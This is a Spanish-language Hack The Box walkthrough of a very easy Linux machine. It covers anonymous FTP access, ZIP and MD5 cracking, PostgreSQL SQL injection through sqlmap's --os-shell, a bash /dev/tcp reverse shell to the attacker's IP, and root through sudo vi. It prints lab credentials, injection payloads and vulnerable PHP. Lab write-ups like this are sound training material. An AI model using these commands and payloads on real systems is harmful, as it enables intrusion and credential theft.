---
Estado: Completado
Plataforma: Hack The Box
SO: Linux
Dificultad: Muy Fácil
VectorInicial: FTP anónimo → ZIP protegido → credenciales web → inyección SQL
ServicioInicial: FTP
PuertoInicial: 21
Credenciales:
  - admin: qwerty789
  - postgres: P@s5w0rd!
Usuarios:
  - postgres
  - root
Privesc: sudo vi sobre pg_hba.conf
Tecnicas:
  - Enumeración de puertos y servicios
  - Acceso FTP anónimo
  - Cracking de ZIP y hashes MD5
  - Inyección SQL (PostgreSQL)
  - Ejecución de comandos con sqlmap os-shell
  - Escalada de privilegios vía sudo vi
Herramientas:
  - gomap
  - ftp
  - zip2john / John the Ripper
  - hashcat
  - sqlmap
Fecha: 2026-08-05
---
Empecemos a resolver esta máquina, lo primero es ver que tenemos delante.

```bash
 settarget 10.129.141.159             
TARGET establecido: 10.129.141.159

 gomap -s -p - $TARGET                              

  ██████╗  ██████╗ ███╗   ███╗ █████╗ ██████╗ 
 ██╔════╝ ██╔═══██╗████╗ ████║██╔══██╗██╔══██╗
 ██║  ███╗██║   ██║██╔████╔██║███████║██████╔╝
 ██║   ██║██║   ██║██║╚██╔╝██║██╔══██║██╔═══╝ 
 ╚██████╔╝╚██████╔╝██║ ╚═╝ ██║██║  ██║██║     
  ╚═════╝  ╚═════╝ ╚═╝     ╚═╝╚═╝  ╚═╝╚═╝

🎯 Scanning 10.129.141.159 (65535 ports, CONNECT scan)

PORT    STATE  SERVICE         VERSION
21      open   ftp             vsFTPd 3.0.3
22      open   ssh             SSH-2.0 - OpenSSH 8.0p1 Ubuntu-6ubuntu0.1
80      open   http            Apache 2.4.41 (Ubuntu)

Host Exposure Summary
- 10.129.141.159 | open ports: 3 | critical: ftp, ssh | exposure: medium

✓ Completed scan in 47.777s | hosts: 1 | open ports: 3
```

Con esto respondemos la primera pregunta que nos hacen.

> Además de SSH y HTTP, ¿qué otros servicios se alojan en este servidor?
> 
> Respuesta: ftp

La siguiente pregunta es algo más difícil:

> Este servicio se puede configurar para permitir el inicio de sesión con cualquier contraseña para un nombre de usuario concreto. ¿Cuál es ese nombre de usuario?
> 
> Respuesta: anonymous

En los servicios *FTP* se puede configurar el usuario `anonymous` con bajos privilegios y que solo pueda ver ciertos ficheros o directorios, pero si no se configura bien, puede ser una puerta de acceso a algo más.

Proseguimos:

> ¿Cómo se llama el archivo descargado a través de este servicio?
> 
> Respuesta: backup.zip

```bash
 ftp $TARGET     
Connected to 10.129.141.159.
220 (vsFTPd 3.0.3)
Name (10.129.141.159:kali): anonymous
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||10980|)
150 Here comes the directory listing.
-rwxr-xr-x    1 0        0            2533 Apr 13  2021 backup.zip
226 Directory send OK.
ftp> 
```

Ahora a por la siguiente:

> ¿Qué script se incluye en el conjunto de herramientas John the Ripper y genera un hash a partir de un archivo ZIP protegido con contraseña en un formato que permita realizar intentos de descifrado?
> 
> Respuesta: zip2john

Es hora de ponernos creativos:

> ¿Cuál es la contraseña del usuario «admin» en la página web?
> 
> Respuesta: qwerty789

```bash
ftp> get backup.zip
local: backup.zip remote: backup.zip
229 Entering Extended Passive Mode (|||10163|)
150 Opening BINARY mode data connection for backup.zip (2533 bytes).
100% |********************************************************************************|  2533       54.97 KiB/s    00:00 ETA
226 Transfer complete.
2533 bytes received in 00:00 (13.89 KiB/s)
ftp> exit
221 Goodbye.

 zip2john backup.zip > backup.txt
ver 2.0 efh 5455 efh 7875 backup.zip/index.php PKZIP Encr: TS_chk, cmplen=1201, decmplen=2594, crc=3A41AE06 ts=5722 cs=5722 type=8
ver 2.0 efh 5455 efh 7875 backup.zip/style.css PKZIP Encr: TS_chk, cmplen=986, decmplen=3274, crc=1B1CCD6A ts=989A cs=989a type=8
NOTE: It is assumed that all files in each archive have the same password.
If that is not the case, the hash may be uncrackable. To avoid this, use
option -o to pick a file at a time.

 john --wordlist=/usr/share/wordlists/rockyou.txt backup.txt 
Using default input encoding: UTF-8
Loaded 1 password hash (PKZIP [32/64])
Will run 6 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
741852963        (backup.zip)     
1g 0:00:00:00 DONE (2026-08-05 14:07) 25.00g/s 307200p/s 307200c/s 307200C/s 123456..hawkeye
Use the "--show" option to display all of the cracked passwords reliably
Session completed.

 catnp index.php    
<!DOCTYPE html>
<?php
session_start();
  if(isset($_POST['username']) && isset($_POST['password'])) {
    if($_POST['username'] === 'admin' && md5($_POST['password']) === "2cb42f8734ea607eefed3b70af13bbd3") {
      $_SESSION['login'] = "true";
      header("Location: dashboard.php");

... SKIP ...

"8t271.5 112.5T1280 512z"/></symbol></svg>

</body>
<!-- partial -->
  
</body>
</html>

 echo '2cb42f8734ea607eefed3b70af13bbd3' > hash.txt

 hashcat -a 0 -m 0 hash.txt /usr/share/wordlists/rockyou.txt
hashcat (v7.1.2) starting

OpenCL API (OpenCL 3.0 PoCL 6.0+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 18.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-haswell-Intel(R) Core(TM) i5-14400F, 2947/5894 MB (1024 MB allocatable), 6MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Early-Skip
* Not-Salted
* Not-Iterated
* Single-Hash
* Single-Salt
* Raw-Hash

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 513 MB (2413 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

2cb42f8734ea607eefed3b70af13bbd3:qwerty789                
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 0 (MD5)
Hash.Target......: 2cb42f8734ea607eefed3b70af13bbd3
Time.Started.....: Wed Aug  5 14:15:18 2026 (1 sec)
Time.Estimated...: Wed Aug  5 14:15:19 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:   324.8 kH/s (0.87ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 104448/14344385 (0.73%)
Rejected.........: 0/104448 (0.00%)
Restore.Point....: 98304/14344385 (0.69%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: Dominic1 -> taniel
Hardware.Mon.#01.: Util: 17%

Started: Wed Aug  5 14:14:57 2026
Stopped: Wed Aug  5 14:15:19 2026
```

Ahora veamos que sigue:

> ¿Qué opción se puede pasar a sqlmap para intentar ejecutar un comando mediante una inyección SQL?
> 
> Respuesta: --os-shell

Sigamos con más cosillas:

> ¿Qué programas puede ejecutar el usuario «postgres» como root mediante «sudo»?
> 
> Respuesta: vi

```bash
 sqlmap -u 'http://10.129.141.159/dashboard.php?search=any+query' --cookie="PHPSESSID=5h5qnm9henukq4bo3fku7argbg" --os-shell
        ___
       __H__
 ___ ___[.]_____ ___ ___  {1.10.6#stable}
|_ -| . [.]     | .'| . |
|___|_  [)]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 09:49:48 /2026-08-07/

[09:49:49] [INFO] resuming back-end DBMS 'postgresql' 
[09:49:49] [INFO] testing connection to the target URL
[09:49:52] [CRITICAL] unable to connect to the target URL ('No route to host'). sqlmap is going to retry the request(s)
[09:49:52] [WARNING] if the problem persists please check that the provided target URL is reachable. In case that it is, you can try to rerun with switch '--random-agent' and/or proxy switches ('--proxy', '--proxy-file'...)
^C

[*] ending @ 09:50:01 /2026-08-07/


    ~   14s  ✔  sqlmap -u 'http://10.129.145.62/dashboard.php?search=any+query' --cookie="PHPSESSID=5h5qnm9henukq4bo3fku7argbg" --os-shell
        ___
       __H__
 ___ ___[(]_____ ___ ___  {1.10.6#stable}
|_ -| . [']     | .'| . |
|___|_  [.]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 09:50:26 /2026-08-07/

[09:50:27] [INFO] testing connection to the target URL
[09:50:27] [INFO] checking if the target is protected by some kind of WAF/IPS
[09:50:27] [INFO] testing if the target URL content is stable
[09:50:27] [INFO] target URL content is stable
[09:50:27] [INFO] testing if GET parameter 'search' is dynamic
[09:50:28] [WARNING] GET parameter 'search' does not appear to be dynamic
[09:50:28] [INFO] heuristic (basic) test shows that GET parameter 'search' might be injectable (possible DBMS: 'PostgreSQL')
[09:50:28] [INFO] testing for SQL injection on GET parameter 'search'
it looks like the back-end DBMS is 'PostgreSQL'. Do you want to skip test payloads specific for other DBMSes? [Y/n] n
for the remaining tests, do you want to include all tests for 'PostgreSQL' extending provided level (1) and risk (1) values? [Y/n] y
[09:50:48] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[09:50:50] [INFO] testing 'Boolean-based blind - Parameter replace (original value)'
[09:50:50] [INFO] testing 'Generic inline queries'
[09:50:50] [INFO] testing 'PostgreSQL AND boolean-based blind - WHERE or HAVING clause (CAST)'
[09:50:51] [INFO] GET parameter 'search' appears to be 'PostgreSQL AND boolean-based blind - WHERE or HAVING clause (CAST)' injectable 
[09:50:51] [INFO] testing 'PostgreSQL AND error-based - WHERE or HAVING clause'
[09:50:51] [WARNING] reflective value(s) found and filtering out
[09:50:51] [INFO] GET parameter 'search' is 'PostgreSQL AND error-based - WHERE or HAVING clause' injectable 
[09:50:51] [INFO] testing 'PostgreSQL inline queries'
[09:50:51] [INFO] testing 'PostgreSQL > 8.1 stacked queries (comment)'
[09:50:51] [WARNING] time-based comparison requires larger statistical model, please wait..... (done)                       
[09:51:01] [INFO] GET parameter 'search' appears to be 'PostgreSQL > 8.1 stacked queries (comment)' injectable 
[09:51:01] [INFO] testing 'PostgreSQL > 8.1 AND time-based blind'
[09:51:12] [INFO] GET parameter 'search' appears to be 'PostgreSQL > 8.1 AND time-based blind' injectable 
[09:51:12] [INFO] testing 'Generic UNION query (NULL) - 1 to 20 columns'
GET parameter 'search' is vulnerable. Do you want to keep testing the others (if any)? [y/N] n
sqlmap identified the following injection point(s) with a total of 34 HTTP(s) requests:
---
Parameter: search (GET)
    Type: boolean-based blind
    Title: PostgreSQL AND boolean-based blind - WHERE or HAVING clause (CAST)
    Payload: search=any query' AND (SELECT (CASE WHEN (8278=8278) THEN NULL ELSE CAST((CHR(116)||CHR(80)||CHR(110)||CHR(81)) AS NUMERIC) END)) IS NULL-- HeVD

    Type: error-based
    Title: PostgreSQL AND error-based - WHERE or HAVING clause
    Payload: search=any query' AND 1346=CAST((CHR(113)||CHR(107)||CHR(107)||CHR(120)||CHR(113))||(SELECT (CASE WHEN (1346=1346) THEN 1 ELSE 0 END))::text||(CHR(113)||CHR(122)||CHR(120)||CHR(118)||CHR(113)) AS NUMERIC)-- NWjW

    Type: stacked queries
    Title: PostgreSQL > 8.1 stacked queries (comment)
    Payload: search=any query';SELECT PG_SLEEP(5)--

    Type: time-based blind
    Title: PostgreSQL > 8.1 AND time-based blind
    Payload: search=any query' AND 1085=(SELECT 1085 FROM PG_SLEEP(5))-- wiIK
---
[09:51:48] [INFO] the back-end DBMS is PostgreSQL
web server operating system: Linux Ubuntu 20.04 or 20.10 or 19.10 (focal or eoan)
web application technology: Apache 2.4.41
back-end DBMS: PostgreSQL
[09:51:49] [INFO] fingerprinting the back-end DBMS operating system
[09:51:49] [INFO] the back-end DBMS operating system is Linux
[09:51:50] [INFO] testing if current user is DBA
[09:51:50] [INFO] retrieved: '1'
[09:51:50] [INFO] going to use 'COPY ... FROM PROGRAM ...' command execution
[09:51:50] [INFO] calling Linux OS shell. To quit type 'x' or 'q' and press ENTER
os-shell> bash -c "bash -i >& /dev/tcp/10.10.17.47/443 0>&1"
do you want to retrieve the command standard output? [Y/n/a] Y

postgres@vaccine:/var/lib/postgresql/11/main$ sudo -l
[sudo] password for postgres: 
Sorry, try again.
[sudo] password for postgres: 
Sorry, try again.
[sudo] password for postgres: 
sudo: 3 incorrect password attempts
postgres@vaccine:/var/lib/postgresql/11/main$ ls
base	     pg_dynshmem   pg_notify	pg_snapshots  pg_subtrans  PG_VERSION	postgresql.auto.conf
global	     pg_logical    pg_replslot  pg_stat       pg_tblspc    pg_wal	postmaster.opts
pg_commit_ts  pg_multixact  pg_serial	pg_stat_tmp   pg_twophase  pg_xact	postmaster.pid
postgres@vaccine:/var/lib/postgresql/11/main$ cd
bash: cd: HOME not set
postgres@vaccine:/var/lib/postgresql/11/main$ cd /usr/
bin/     games/   include/ lib/     lib32/   lib64/   libexec/ libx32/  local/   sbin/    share/   src/     
postgres@vaccine:/var/lib/postgresql/11/main$ cd /home/
postgres@vaccine:/home$ ls
ftpuser  simon
postgres@vaccine:/home$ ls simon/
postgres@vaccine:/home$ ls ftpuser/
ftp
postgres@vaccine:/home$ cd /var/lib/postgresql/
postgres@vaccine:/var/lib/postgresql$ ls
11  user.txt
postgres@vaccine:/var/lib/postgresql$ cat user.txt 
[flag omitida]
postgres@vaccine:/var/lib/postgresql/11/main$ cd /var/
backups/ crash/   lib/     lock/    mail/    run/     spool/   www/     
cache/   ftp/     local/   log/     opt/     snap/    tmp/     
postgres@vaccine:/var/lib/postgresql/11/main$ cd /var/www/html/
bg.png         dashboard.css  dashboard.js   dashboard.php  index.php      license.txt    style.css      
postgres@vaccine:/var/lib/postgresql/11/main$ cd /var/www/html/
postgres@vaccine:/var/www/html$ cat dashboard.php 
<!DOCTYPE html>
<html lang="en" >
<head>
  <meta charset="UTF-8">
  <title>Admin Dashboard</title>
  <link rel="stylesheet" href="./dashboard.css">
  <script src="https://use.fontawesome.com/33a3739634.js"></script>

</head>
<body>
<!-- partial:index.partial.html -->
<body>
 <div id="wrapper">
 <div class="parent">
  <h1 align="left">MegaCorp Car Catalogue</h1>
<form action="" method="GET">
<div class="search-box">
  <input type="search" name="search" placeholder="Search" />
  <button type="submit" class="search-btn"><i class="fa fa-search"></i></button>
</div>
</form>
  </div>
  
  <table id="keywords" cellspacing="0" cellpadding="0">
    <thead>
      <tr>
        <th><span style="color: white">Name</span></th>
        <th><span style="color: white">Type</span></th>
        <th><span style="color: white">Fuel</span></th>
        <th><span style="color: white">Engine</span></th>
      </tr>
    </thead>
    <tbody>
	<?php
	session_start();
	if($_SESSION['login'] !== "true") {
	 header("Location: index.php");
	 die();
	}
	try {
	 $conn = pg_connect("host=localhost port=5432 dbname=carsdb user=postgres password=P@s5w0rd!");
	}

	catch ( exception $e ) {
	 echo $e->getMessage();
	}

	if(isset($_REQUEST['search'])) {

	 $q = "Select * from cars where name ilike '%". $_REQUEST["search"] ."%'";

	 $result = pg_query($conn,$q);

	 if (!$result)
	 {
			   die(pg_last_error($conn));
	 }
	 while($row = pg_fetch_array($result, NULL, PGSQL_NUM))
	     {
		echo "
		 <tr>
		   <td class='lalign'>$row[1]</td>
		   <td>$row[2]</td>
		   <td>$row[3]</td>
		   <td>$row[4]</td>
		 </tr>";
	   }
	}
	else {
		
	 $q = "Select * from cars";

	 $result = pg_query($conn,$q);

	 if (!$result)
	 {
			   die(pg_last_error($conn));
	 }
	 while($row = pg_fetch_array($result, NULL, PGSQL_NUM))
	     {
		echo "
		 <tr>
		   <td class='lalign'>$row[1]</td>
		   <td>$row[2]</td>
		   <td>$row[3]</td>
		   <td>$row[4]</td>
		 </tr>";
	   }
	}


      ?>
    </tbody>
  </table>
 </div> 
</body>
<!-- partial -->
  <script src='https://cdnjs.cloudflare.com/ajax/libs/jquery/2.1.3/jquery.min.js'></script>
<script src='https://cdnjs.cloudflare.com/ajax/libs/jquery.tablesorter/2.28.14/js/jquery.tablesorter.min.js'></script><script  src="./dashboard.js"></script>

</body>
</html>
postgres@vaccine:/var/www/html$ sudo -l
[sudo] password for postgres: 
Matching Defaults entries for postgres on vaccine:
    env_keep+="LANG LANGUAGE LINGUAS LC_* _XKB_CHARSET", env_keep+="XAPPLRESDIR XFILESEARCHPATH XUSERFILESEARCHPATH",
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, mail_badpass

User postgres may run the following commands on vaccine:
    (ALL) /bin/vi /etc/postgresql/11/main/pg_hba.conf
postgres@vaccine:/var/www/html$
```

La siguiente cuestión se resolvió en nuestra búsqueda de saber qué puede ejecutar el usuario `sudo -l`.

> Envía el archivo «flag» que se encuentra en el directorio de inicio del usuario «postgres».
> 
> Respuesta: [flag omitida]

Y la última cuestión:

> Envía el archivo «flag» que se encuentra en el directorio de inicio de «root».
> 
> Respuesta: [flag omitida]

```bash
postgres@vaccine:/var/lib/postgresql/11/main$ sudo /bin/vi /etc/postgresql/11/main/pg_hba.conf
[sudo] password for postgres: 

root@vaccine:/var/lib/postgresql/11/main# whoami
root
root@vaccine:/var/lib/postgresql/11/main# ls /root/
pg_hba.conf  root.txt  snap
root@vaccine:/var/lib/postgresql/11/main# cat /root/root.txt 
[flag omitida]
root@vaccine:/var/lib/postgresql/11/main#
```
